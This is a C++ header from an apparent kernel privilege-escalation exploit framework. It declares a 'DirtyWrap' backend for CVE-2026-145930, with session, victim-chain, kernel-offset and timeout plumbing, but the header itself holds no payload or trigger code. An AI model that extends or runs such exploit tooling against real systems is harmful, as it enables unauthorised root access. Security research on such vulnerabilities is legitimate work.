#ifndef LSPRIVILEGE_CVE2026_145930_BACKEND_HPP
#define LSPRIVILEGE_CVE2026_145930_BACKEND_HPP

#include <concepts>

#include "profile/model.h"
#include "route/backend_contract.hpp"
#include "route/component_catalog.hpp"
#include "route/route_policy.hpp"
#include "session/backend/cve_2026_145930/dirtywrap_procedure.hpp"
#include "session/exploit_session.hpp"
#include "session/stage_types.hpp"

namespace lsprivilege::session::backend {
    /* DirtyWrap backend: the UMH frontend's setup/disarm stage. It runs without
     * a PI middleware, so the only instantiated middleware parameter is the
     * genuine route::NoMiddlewarePolicy tag. The procedure produces the gate
     * state consumed by the frontend; this stage writes no VictimChain fields.
     * The template definition lives in cve_2026_145930_backend.cpp with an explicit
     * instantiation for NoMiddlewarePolicy. */
    struct DirtyWrapPolicy final {
        static constexpr runtime::BackendKind kind = runtime::BackendKind::Cve2026_145930;

        template <class Middleware>
            requires route::NoMiddleware<Middleware>
        [[nodiscard]] static StageResult run(ExploitSession &session,
                                             const profile::kernel_offsets &decoded,
                                             const char *debug_dir, bool force_attack,
                                             VictimChain &chain);
    };

    /* Pure conversion from decoded profile settings to the procedure config. */
    [[nodiscard]] inline dirtywrap::DirtyWrapConfig dirtywrap_config_from_settings(
        const profile::DirtyWrapSettings &settings) noexcept {
        return dirtywrap::DirtyWrapConfig{
            .trigger_timeout_ms = settings.trigger_timeout_ms,
            .helper_timeout_ms = settings.helper_timeout_ms,
        };
    }

    static_assert(DirtyWrapPolicy::kind == runtime::backend::Cve2026_145930::kind);
    static_assert(runtime::backend_available(DirtyWrapPolicy::kind));
    static_assert(runtime::BackendIdentity<DirtyWrapPolicy>);
    static_assert(runtime::BackendExecution<DirtyWrapPolicy, route::NoMiddlewarePolicy>);
    static_assert(!runtime::BackendExecution<DirtyWrapPolicy, route::SelectPolicy>);
    static_assert(!runtime::BackendExecution<DirtyWrapPolicy, route::TcpPolicy>);
    static_assert(!runtime::BackendExecution<DirtyWrapPolicy, route::MulticastPolicy>);
} // namespace lsprivilege::session::backend

#endif
